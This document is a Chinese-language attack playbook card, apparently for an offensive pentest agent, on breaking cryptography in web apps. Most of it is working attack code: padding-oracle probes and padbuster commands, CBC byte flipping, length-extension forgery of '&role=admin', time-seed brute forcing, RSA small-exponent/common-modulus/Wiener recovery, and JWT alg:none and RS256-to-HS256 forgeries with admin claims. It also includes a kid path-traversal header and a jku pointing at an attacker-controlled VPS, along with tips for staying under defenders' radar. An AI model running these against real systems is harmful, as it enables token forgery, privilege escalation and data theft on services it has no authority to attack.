---
name: crypto-attack
aliases: ["参数base64解出来是密文", "sign签名能不能改", "JWT换个算法能不能过", "报错说padding不对", "兑换码能不能推下一张"]
description: >-
  密文 / 签名 / HMAC / padding oracle / JWT 算法 / 弱随机 / 长度扩展 / 时序 这几类信号出现在参数、Cookie、
  令牌、报错文案里时用。触发：参数值是 base64 且解码后长度对齐 8 或 16 字节；`enc=` / `sign=` / `sig=` / `_t=`
  成对出现；Cookie 解出乱码；JWT 头是 `{"alg":"RS256"}`；兑换码连号可推；报错里有 `pad`、`bad decrypt`、
  `Invalid padding`；同一口令两次 hash 相同且无盐；hash 是 32 / 40 位裸 hex。
  产出：模式判定（ECB / CBC / CTR / GCM）+ 一条可复现的破法 + 明文或伪造物是否被服务端接受。
group: nonweb
chain_stage: ④ 密码学攻击
absorbed:
  - crypto-toolkit（本体已并入 cards/biz/response-decrypt-recover，本卡只取模式识别与破法口径）
  - crypto-web-attack（同上，本卡取 Web 侧密文 / 签名面的探测顺序）
  - crypto-web-campaign-patterns（本体已并入 cards/biz/payment-integrity，本卡取签名面判据）
  - hash-attack-techniques §1 长度扩展 / §5 HMAC 时序 / §8 加盐与口令哈希
  - rsa-attack-techniques §1 分解 / §2 小指数 / §3 Wiener / §5 共模 / §6 预言机
  - constant-time-testing 四种违规模式、dudect 与 Welch t 检验的显著性口径
version: 1.0.0
---

# 密码学攻击（模式识别 → oracle → 明文与伪造物）

## 一、触发信号

- 参数 / Cookie / header 里的 base64 串，解码后长度是 8 或 16 的整数倍（块密码）；带 `==` 但长度随意的是流式（CTR / GCM）；响应体像二进制却走 base64、每次请求密文都变而业务语义不变（IV / nonce 每请求重生成）。
- 固定成对字段：`enc=…&sign=…`、`data=…&sig=…`、`token=…&ts=…&nonce=…`、小程序报文里的 `sign`。
- 令牌三段 `xxx.yyy.zzz`，第一段 base64url 解出 `{"alg":…,"typ":"JWT"}`。
- 报错吐实现细节：`Invalid padding`、`padding is invalid and cannot be removed`、`bad decrypt`、`Given final block not properly padded`、`MAC check failed`、`Signature mismatch`。
- 弱随机：兑换码 / 邀请码单调连号、同一秒注册的两个账号 ID 相邻、`X-Request-Id` 可推下一个。
- 库里 hash 无盐、md5 小写 32 位、`sha1(口令)` 直接当签名；`Authorization` 换掉 `alg` 就换验证分支，头里还有可改的 `kid` / `jku`。

## 二、判据

| 级别 | 判定 | 门槛 |
|---|---|---|
| `crypto-confirmed` | 拿到密钥 / 私钥 / HMAC 密钥本体，或用它签出的伪造物被服务端接受 | 二选一：服务端对**我方伪造**的对象回 200 且业务生效（改自己角色起作用、读到他处数据）；或密钥明文出现在响应 / 配置 / git 历史里 |
| `decrypt-proven` | 解出明文，密钥没落地 | 明文含已知结构或通过校验位：`json.loads` 成功、含已知字段名、CRC / 校验位对得上、前缀命中业务常量、解出的口令能登录现有账号 |
| `oracle-only` | 只证明存在差分预言机，一个明文块都没解出 | 差分在 ≥3 次独立复现里稳定；且随机改**中间块**不产生同样分裂（排除长度 / 补齐带来的假差分） |
| `false-positive` | 差异来自非密码学因素 | 差异随请求次数漂移、来自 base64 补位、来自 WAF / 缓存 / 限速，或随机密文同样出现该差异 |

硬门槛：任何一档都给「差分可复现 ≥3 次 + 反例（随机改一字节不产生同样差分）」两条。走完 `decrypt-proven` 必须把明文原样贴进证据文件，不许只写「已解出」。

## 三、命令

### 3.1 模式识别（先判模式，再选破法）
```bash
# ECB：提交 4 块相同明文（16B×4），密文块重复即 ECB。只交 1 个块没有可比对象，判不出来
curl -s "http://<TARGET>/api/enc?d=$(head -c 64 /dev/zero | tr '\0' 'A')" -o ecb.txt
python3 - ecb.txt <<'EOF'
import base64, collections, re, sys; b = base64.b64decode(re.sub(rb'[^A-Za-z0-9+/=]', b'', open(sys.argv[1], 'rb').read()) + b'===')
blk = [b[i:i+16] for i in range(0, len(b), 16)]; dup = [k for k, v in collections.Counter(blk).items() if v > 1]
print('blocks=%d dup=%d -> %s' % (len(blk), len(dup), 'ECB' if dup else 'NOT-ECB'), [k.hex() for k in dup])
EOF
```
```python
# CBC：改 C_i 只动 P_{i+1} 的对应位（P_i 整块乱码）；IV 在串头就翻第 0 块 → 首块明文直接可控
# CTR：同一 nonce 下 keystream 恒定 → 已知一组 (P, C) 即得 keystream，任意等长明文可加密（可预测）
ks = bytes(c ^ p for c, p in zip(ct1, pt1)); ct2 = bytes(x ^ k for x, k in zip(target_pt, ks))
# GCM nonce 复用：两次密文异或 = 两次明文异或，不碰密钥就剥出一半信息
print(bytes(a ^ b for a, b in zip(ct1, ct2)).hex())
# 认证面：同 nonce 时 E_K(J0) 相同，tag1^tag2 把它消掉 → 差值 GHASH 是 H 的一元多项式，GF(2^128) 求根得 H 即可伪造 tag（现成实现 google/nonce-disrespect）
```

### 3.2 padding oracle 探测（先拿差分，再上 padbuster）
```bash
# 差分矩阵：固定长度、只翻最后一块最后一字节，按 (状态码, 长度) 聚类；有预言机必然分成两簇
python3 - <<'EOF'
import base64, json, urllib.request, urllib.error, collections
U, CT, CK = 'http://<TARGET>/api/decrypt', base64.b64decode('<CIPHERTEXT_B64>'), '<COOKIE>'
def send(i):
    c = bytearray(CT); c[-1] ^= i
    r = urllib.request.Request(U, json.dumps({'data': base64.b64encode(c).decode()}).encode(), {'Content-Type': 'application/json', 'Cookie': CK})
    try:    x = urllib.request.urlopen(r, timeout=10); return x.status, len(x.read())
    except urllib.error.HTTPError as e: return e.code, len(e.read() or b'')
g = collections.defaultdict(list)
for i in range(256): g[send(i)].append(i)
for k, v in sorted(g.items(), key=lambda x: -len(x[1])): print('status=%s len=%s n=%d head=%s' % (k[0], k[1], len(v), v[:6]))
EOF
```
```bash
# 有差分 → padbuster 解（POST 加 -post '<body>'；密文位置写 <CT>）
padbuster "http://<TARGET>/api/decrypt?data=" "<CIPHERTEXT_B64>" 16 -cookies '<COOKIE>' -encoding 0 -error 'Invalid padding' -log
# 状态码全一样时打耗时：有效 padding 多走一次 HMAC / 反序列化，min 比均值抗抖动
for i in $(seq 1 40); do d=$(python3 -c "import base64;c=bytearray(base64.b64decode('<CT>'));c[-1]^=1;print(base64.b64encode(c).decode())"); curl -s -o /dev/null -w '%{time_total}\n' "http://<TARGET>/api/decrypt?data=$d"; done | sort -n | head -1
```

### 3.3 CBC 字节翻转（已知明文改字段）
```python
import base64; ct = bytearray(base64.b64decode('<CIPHERTEXT_B64>'))
blk, off, known, want = <BLOCK_INDEX>, <BYTE_OFFSET>, ord('<KNOWN_CHAR>'), ord('<WANT_CHAR>')
ct[off if blk == 0 else (blk - 1) * 16 + off] ^= known ^ want   # 首块翻 IV，其余翻前一块同位置
print(base64.b64encode(bytes(ct)).decode())
```
代价一次说清：翻 C[blk-1] 会让 P[blk-1] 整块变乱码。JSON 里就把乱码块推到一个可丢弃字段或自由文本上；改完整串必须能过服务端解析，否则这一步等于没做。

### 3.4 长度扩展（`H(K||msg)` 型 MAC）
```bash
# 已知 MAC 与原文、不知 secret：secret 长度 1..32 逐个试，哪个被服务端接受就是真长度
for k in $(seq 1 32); do
  out=$(hash_extender --data '<ORIG_MSG>' --secret $k --append '&role=admin' --signature '<KNOWN_MAC_HEX>' --format sha256 --out-data-format=url --quiet)
  mac=$(printf '%s' "$out" | sed -n 's/^New signature: //p'); dat=$(printf '%s' "$out" | sed -n 's/^New string: //p')
  printf '%2d %s\n' "$k" "$(curl -s -o /dev/null -w '%{http_code}' "http://<TARGET>/check?data=$dat&mac=$mac")"
done
# hashpump 等价：hashpump -s <MAC> -d '<ORIG>' -k <SECRET_LEN> -a '&role=admin'；python 侧 hlextend.new('sha256').extend(...)
```

### 3.5 弱随机与时间种子
```bash
# PHP mt_rand：php_mt_seed <MT_RAND_OUTPUT_INT> 反推种子（吃十进制值）；自写服务按时间种子爆破时前后都扫，本机与服务器时钟差几小时是常态
python3 - <<'EOF'
import datetime, random
observed, base = '<OBSERVED_TOKEN>', int(datetime.datetime.now().timestamp())
for unit, span, step in (('s', 86400 * 3, 1), ('ms', 3600 * 6, 1000)):
    for ts in range(base - span, base + span, step):
        s = ts if unit == 's' else ts // 1000 * 1000; random.seed(s)
        if str(random.getrandbits(32)) == observed:
            random.seed(s); print('HIT', unit, s, datetime.datetime.utcfromtimestamp(s), 'next', random.getrandbits(32)); raise SystemExit
print('未命中：用响应 Date 头对齐基准，或换算法（uuid1 / V8 Math.random 要还原内部状态）')
EOF
```

### 3.6 RSA 常见错用（小 e / 共模 / Wiener）
```python
from gmpy2 import iroot, gcdext, invert, isqrt, is_square; from sympy import Rational, continued_fraction
n, e, c = <N>, <E>, <C>
m, exact = iroot(c, e)                                    # ① 小 e 无模约减：m^e < n 时开方即明文
print('exact=', exact, bytes.fromhex(format(int(m), 'x')))
g, s1, s2 = gcdext(<E1>, <E2>)                            # ② 共模：同一 n、两个互素 e
c1, c2 = invert(<C1>, n) if s1 < 0 else <C1>, invert(<C2>, n) if s2 < 0 else <C2>
print(bytes.fromhex(format(int(pow(c1, abs(s1), n) * pow(c2, abs(s2), n) % n), 'x')))
for cf in continued_fraction(Rational(e, n)).convergents(): # ③ Wiener：e/n 的收敛子直接给 d
    k, d = int(cf.p), int(cf.q)
    if not k or (e * d - 1) % k: continue
    s = n - (e * d - 1) // k + 1
    if s * s - 4 * n >= 0 and is_square(s * s - 4 * n):
        print('d=', d, 'pt=', pow(c, d, n).to_bytes(256, 'big').lstrip(b'\0')); break
```
手里有一批公钥时先两两求公因子：`gcd(<N1>,<N2>)` 非 1 就当场分解两条链，比任何格攻击快。

### 3.7 JWT 算法混淆（alg:none 与 RS→HS）
```bash
# alg:none 五种拼写全打一遍——库的容错往往只做在其中一种上
python3 - <<'EOF'
import base64, json
b64 = lambda b: base64.urlsafe_b64encode(b).rstrip(b'=').decode()
pl = b64(json.dumps({"sub": "1", "role": "admin", "exp": 1893456000}, separators=(',', ':')).encode())
for a in ('none', 'None', 'NONE', 'nOnE', 'nOne'): print(b64(json.dumps({"alg": a, "typ": "JWT"}, separators=(',', ':')).encode()) + '.' + pl + '.')
EOF
```
```python
import jwt                                    # RS256 → HS256：把公钥 PEM 当 HMAC 密钥签
pub = open('<PUBKEY>.pem', 'rb').read()       # 从 /jwks.json 或 /.well-known/openid-configuration 取
print(jwt.encode({"sub": "1", "role": "admin", "exp": 1893456000}, pub, algorithm='HS256'))
# 同族两条：kid 拼进文件 / SQL / 命令 → {"alg":"HS256","kid":"../../../../dev/null"} 用空串签；jku / x5u 指向自控地址 → {"jku":"http://<VPS>/jwks.json"} 让服务端拉我方公钥
```

### 3.8 HMAC 时序侧信道（先算样本量）
```python
import statistics, time, urllib.request
# 样本量：Welch 两样本检验 α=0.001（z≈3.29）、power=0.8（z≈0.84）→ n/组 ≈ 39.2/d²，d = 耗时差/组内标准差，t = (m1-m2)/sqrt(s1²/n1+s2²/n2)；d=0.5→157，d=0.2→980，d=0.1→3920，d=0.05→15680
def sample(url, mac, k=15):                   # 每候选采 k 次取最小值：最小值最接近纯算力，抖动靠 min 削
    best = 1e18
    for _ in range(k):
        s = time.perf_counter_ns(); urllib.request.urlopen('%s&mac=%s' % (url, mac), timeout=10).read()
        best = min(best, time.perf_counter_ns() - s)
    return best
```
门槛：单次 |t| 冲高不算；三次独立复跑同向且 |t| 都 > 3.29 才算候选。远端噪声下要吃几十万次请求（Brumley-Boneh 打 OpenSSL 用了百万级查询）——先在本地回环拿到信号，再上远端。

## 四、升级路径

| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| 解出明文且含业务字段 | 改字段做越权 / 状态机 / 金额 | `cards/authz/*`、`cards/biz/*` |
| 伪造出被接受的令牌 | 会话生命周期、刷新链、登出失效 | `cards/auth/jwt-abuse`、`cards/auth/session-token-lifecycle` |
| 恢复密钥或私钥本体 | 走同一条路径批量签任意对象 | 本卡 §3.7，落到 `cards/biz/payment-integrity` |
| 只有 oracle 差分、无明文 | 升成整块解密（Bleichenbacher / Manger） | 本卡 §3.2 的 padbuster |
| 加密来自前端 JS | 先还原算法与 key 的来源 | `cards/recon/js-spa-api-contract`、`cards/biz/response-decrypt-recover` |
| 撞到 TLS 握手 / 证书链 | 那是实现层与设备面 | `cards/nonweb/vpn-edge-appliance` |

## 五、常见假阴性

1. **IV 与密文一起变就判「首块不可控」**：翻转时只改密文块不改 IV，首块永远是乱码。把 IV 当第 0 块一起翻（§3.3 的 `blk == 0` 分支）。
2. **oracle 只回 500 就判「无差分」**：状态码与长度都统一时，差分藏在耗时与二次处理里（有效 padding 多走一次 HMAC / 反序列化）。改打 `%{time_total}` 的最小值差分。
3. **时钟偏移把时间种子爆破打死**：种子取自服务器时钟，与本机差几小时。只扫本机 ±1 分钟必然空手，扫 ±3 天（秒种子）、±6 小时（毫秒种子）并用 `Date` 头对齐。
4. **`alg:none` 被拒就判「算法面关了」**：库只拒 none 这一支，RS→HS 混淆照样过，`kid` / `jku` 还是另外两条。none 失败后必测 §3.7 的 HS 混淆与 kid 注入。
5. **长度扩展对 HMAC 无效就判「没有伪造面」**：HMAC 免疫，`H(K||msg)` 不免疫。先确认构造（源码里 `hashlib.md5(key + msg)` 形态、MAC 是否裸 hex）。
6. **base64 变体吃错当成「密文坏了」**：URL-safe 的 `-_` 不换 `+/`、补位不足就抛异常。先 `tr -- '-_' '+/'` 再补 `=` 到 4 的倍数。

## 六、清理与留痕

- 脚本与密文样本落 `runs/<HOST>-crypto/`，每个 oracle 请求带唯一标记 `X-Probe: <CASE>`，事后在 access.log 里对齐自己的流量；oracle 探测每字节 256 次请求、几十字节就是上万次 500/400，报告写明请求量、时间窗、来源 IP，别让它变成防守方眼里的异常。
- 恢复的密钥 / 私钥写 `runs/cred-<HOST>.txt`，正文只放 sha256 前 8 字节 + 生效证明；明文密钥不进报告。
- 收工断干净：`pkill -f padbuster`、停掉抓包用的 `mitmproxy` / `burp`、撤掉自控 `jku` 的临时 HTTP 服务。
- 同一 Cookie 连打几万次必触发风控；开打前读一次 `X-RateLimit-*` 与锁定策略，被锁就换自建测试账号（自建账号只留痕，不计分）。

## 七、与相邻卡的分工

本卡只做密码学层面的破：模式判定、oracle 差分、密钥与明文恢复、伪造物构造与验证。拿到明文之后打什么（越权、业务逻辑、批量导出）交给 `cards/authz/*` 与 `cards/biz/*`；令牌的会话生命周期与刷新链交给 `cards/auth/jwt-abuse`；加密参数从哪段前端 JS 来、怎么还原算法与内嵌 key，交给 `cards/recon/js-spa-api-contract` 与 `cards/biz/response-decrypt-recover`。传输层协议实现与证书链不归本卡。
